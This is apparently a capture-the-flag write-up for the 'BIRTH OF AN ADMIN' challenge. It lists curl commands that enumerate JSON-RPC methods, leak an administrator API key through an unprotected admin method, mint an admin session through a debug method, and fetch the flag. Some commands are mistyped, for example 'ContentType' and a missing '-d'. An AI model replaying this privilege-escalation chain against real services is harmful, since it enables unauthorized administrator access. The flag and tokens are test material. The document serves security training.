Challenge Title: BIRTH OF AN ADMIN 
 
Flag:  HQ11{843deb2ed12ea104c39025caedc9817d} 
 

1. Requested the CAPTCHA challenge: 
2. curl -s http://challenge.tcshackquest.com:34912/_discovery/captcha 
3. Solved the expression 0xC3 XOR 0xC8 = 11 and verified it: 
4. curl -s -X POST "http://challenge.tcshackquest.com:34912/_discovery/captcha/verify" -H "ContentType: application/json" -d '{"challengeId":"34c456d49fa57c60ad20d6c242241621","answer":"11"}' | tee verify.json | python3 -m json.tool 
5. Saved the discovery token: 
6. DISCOVERY_TOKEN="5eb41e6ee528beb1fba001e2684e804b22ecd9af88f4ac42" 
7. Logged in using the credentials found in the JavaScript: 
8. curl -i -c cookies.txt -X POST "http://challenge.tcshackquest.com:34912/api/auth/login" -H "Content-Type: application/json" -d '{"email":"ctfplayer@hq.com","password":"welcome123"}' 
9. Enumerated the available RPC methods: 
10. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"system.listAllMethods","params":{},"id":1}' | python3 -m json.tool 
11. Found two interesting internal methods: admin.getUserDetails and debug.getSessionToken. 
12. Inspected their information: 
13. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"system.getMethodInfo","params":{"method":"debug.getSessionToken"},"id":1}' | python3 -m json.tool 
14. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"system.getMethodInfo","params":{"method":"admin.getUserDetails"},"id":2}' | python3 -m json.tool 
15. Checked the current profile 
16. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"user.getProfile","params":{},"id":3}' | python3 -m json.tool 
17. Tested the required parameters 
18. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"debug.getSessionToken","params":{},"id":4}' | python3 m json.tool 
19. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"admin.getUserDetails","params":{},"id":5}' | python3 -m json.tool 
20. Checked available services: 
21. curl -s -b cookies.txt "http://challenge.tcshackquest.com:34912/api/v1/services" | python3 -m json.tool 
22. Requested administrator details using user ID 1: 
23. curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"admin.getUserDetails","params":{"userId":1},"id":6}' | python3 -m json.tool 
24. Also checked user ID 2: 
curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"admin.getUserDetails","params":{"userId":2},"id":7}' | python3 -m json.tool 
25. Used the exposed administrator API key to generate a session: 
curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"debug.getSessionToken","params":{"apiKey":"hvn_adm_bd146ce5bce4bf529cebc886c6aaa3ef0d16ac84c653c68c"},"id":8}' | tee admin_session.json | python3 -m json.tool 
26. Generated a fresh admin session: 
curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b cookies.txt d '{"jsonrpc":"2.0","method":"debug.getSessionToken","params":{"apiKey":"hvn_adm_bd146ce5bce4bf529cebc886c6aaa3ef0d16ac84c653c68c"},"id":10}' | python3 -m json.tool 
27. Saved the new token: 
ADMIN_TOKEN="2b7567496df9d16578fcd0304323e8e65bb29952957a26575b248c8399268d2d" 
28. Verified the administrator identity: 
curl -s -b "session_token=$ADMIN_TOKEN" "http://challenge.tcshackquest.com:34912/api/v1/me" | python3 -m json.tool 
29. Checked administrator system statistics: 
curl -s -X POST "http://challenge.tcshackquest.com:34912/api/rpc" -H "ContentType: application/json" -H "X-Discovery-Token: $DISCOVERY_TOKEN" -b "session_token=$ADMIN_TOKEN" -d '{"jsonrpc":"2.0","method":"admin.getSystemStats","params":{},"id":11}' | python3 -m json.tool 
30. Finally, accessed the protected secrets page: 
curl -i -b "session_token=$ADMIN_TOKEN" "http://challenge.tcshackquest.com:34912/secrets" 
31. FLAG : HQ11{843deb2ed12ea104c39025caedc9817d}
